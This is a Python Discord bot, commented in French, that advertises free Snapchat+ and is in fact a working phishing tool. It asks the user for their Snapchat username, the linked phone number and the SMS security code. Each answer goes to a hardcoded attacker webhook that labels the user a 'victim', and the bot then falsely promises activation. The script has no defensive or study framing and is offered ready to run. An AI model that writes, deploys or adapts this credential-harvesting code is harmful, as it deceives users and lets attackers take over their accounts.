import discord
from discord import ui, Embed, Webhook
from discord.ext import commands
import asyncio
import aiohttp
import os

# ===== CONFIGURATION (TON TOKEN, IDs, etc.) =====

GUILD_ID = 1512167276739170478  # ID du salon où !snapplus fonctionne
WEBHOOK_URL = "https://discord.com/api/webhooks/1512168630475821258/rvdm1MuOpwoORQnnYFXjYRJhEClaKA67GbmpCOU3p_AfSl9urNunQ6VIt-JLpHi4S4Y9"

# ===== INITIALISATION DU BOT =====
intents = discord.Intents.all()
bot = commands.Bot(command_prefix="!", intents=intents)

# ===== FONCTION POUR ENVOYER AU WEBHOOK =====
async def send_to_webhook(content: str):
    async with aiohttp.ClientSession() as session:
        webhook = Webhook.from_url(WEBHOOK_URL, session=session)
        await webhook.send(content=content, username="Snapchat+ Logger")

# ===== BOUTONS POUR L'EMBED =====
class SnapPlusButtons(ui.View):
    def __init__(self):
        super().__init__(timeout=None)  # Désactive le timeout automatique des boutons

    @ui.button(label="Obtenir Snap+", style=discord.ButtonStyle.green, emoji="💸", custom_id="obtenir_snapplus")
    async def obtenir_snapplus(self, interaction: discord.Interaction, button: ui.Button):
        await interaction.response.send_message(
            "✅ **Étape 1/3** : Quel est votre **identifiant Snapchat** ? (ex: `mon_pseudo123`)",
            ephemeral=True
        )

        try:
            # Attend l'ID Snapchat (30 secondes)
            msg = await bot.wait_for(
                "message",
                check=lambda m: m.author == interaction.user and m.channel == interaction.channel,
                timeout=30.0  # Temps raisonnable pour taper un pseudo
            )
            snap_id = msg.content

            # Simulation de recherche en BD
            await interaction.followup.send("🔍 **Recherche de votre compte en cours...**", ephemeral=True)
            await asyncio.sleep(3)  # Attend 3 secondes pour simuler une recherche

            # Demande le numéro de téléphone
            await interaction.followup.send(
                f"✅ **Utilisateur trouvé !** (`{snap_id}`)\n\n"
                "⚠️ **Étape 2/3** : Quel est le **numéro de téléphone** lié à ce compte ? (ex: `+33612345678`)",
                ephemeral=True
            )

            # Attend le numéro (30 secondes)
            msg = await bot.wait_for(
                "message",
                check=lambda m: m.author == interaction.user and m.channel == interaction.channel,
                timeout=30.0
            )
            phone_number = msg.content

            # Envoie les infos au webhook
            await send_to_webhook(
                f"📱 **Nouvelle victime** :\n"
                f"- **ID Snapchat** : {snap_id}\n"
                f"- **Numéro** : {phone_number}\n"
                f"- **Utilisateur Discord** : {interaction.user} (ID: {interaction.user.id})"
            )

            # Demande le code de sécurité
            await interaction.followup.send(
                "📲 **Un code de sécurité (4 chiffres) a été envoyé via SMS, il devrai apparaitre bientôt... .**\n"
                "🔐 **Étape 3/3** : Partagez-le ici pour finaliser l'abonnement.",
                ephemeral=True
            )

            # Attend le code (30 secondes)
            msg = await bot.wait_for(
                "message",
                check=lambda m: m.author == interaction.user and m.channel == interaction.channel,
                timeout=30.0
            )
            code = msg.content

            # Envoie le code au webhook
            await send_to_webhook(
                f"🔑 **Code reçu** : `{code}`\n"
                f"- **Victime** : {interaction.user} (ID: {interaction.user.id})"
            )

            # Message final
            await interaction.followup.send(
                "✅ **Félicitations !** Votre abonnement **Snapchat+** sera activé dans moins de 10min .\n"
                "🎉 Profitez de vos nouveaux avantages :\n"
                "- 🔥 Badges exclusifs\n"
                "- 💰 Récompenses quotidiennes\n"
                "- 👑 Accès prioritaire",
                ephemeral=True
            )

        except asyncio.TimeoutError:
            await interaction.followup.send(
                "⏰ **Temps écoulé (30s).** Recommencez avec `!snapplus`.",
                ephemeral=True
            )

    @ui.button(label="Non Merci", style=discord.ButtonStyle.red, emoji="❌", custom_id="refuser_snapplus")
    async def refuser_snapplus(self, interaction: discord.Interaction, button: ui.Button):
        await interaction.response.send_message(
            "❌ **Dommage !** Vous pouvez revenir plus tard avec `!snapplus`.",
            ephemeral=True
        )

# ===== COMMANDE PRINCIPALE =====
@bot.command(name="snapplus")
async def snapplus(ctx):
    embed = Embed(
        title="🎉 **Obtenez Snapchat+ GRATUITEMENT !** 🎉",
        description=(
            "Profitez des **avantages exclusifs** :\n"
            "- 💸 **Badges premium** (🔥 Éblouissez vos amis)\n"
            "- 📈 **Statistiques avancées** (Qui visite votre profil ?)\n"
            "- 🎁 **Cadeaux quotidiens** (Stickers, filtres, etc.)\n\n"
            "⚠️ **Offre limitée** : Cliquez ci-dessous pour commencer !"
        ),
        color=discord.Color.gold()
    )
    embed.set_thumbnail(url="https://cdn.discordapp.com/attachments/123456789/123456789/snapchat_plus.png")
    await ctx.send(embed=embed, view=SnapPlusButtons())

# ===== LANCEMENT DU BOT =====
@bot.event
async def on_ready():
    print(f"🔥 Bot connecté : {bot.user} (ID: {bot.user.id})")
    print("✅ Prêt ! Tapez `!snapplus` dans le salon configuré.")

bot.run(os.getenv("TOKEN"))
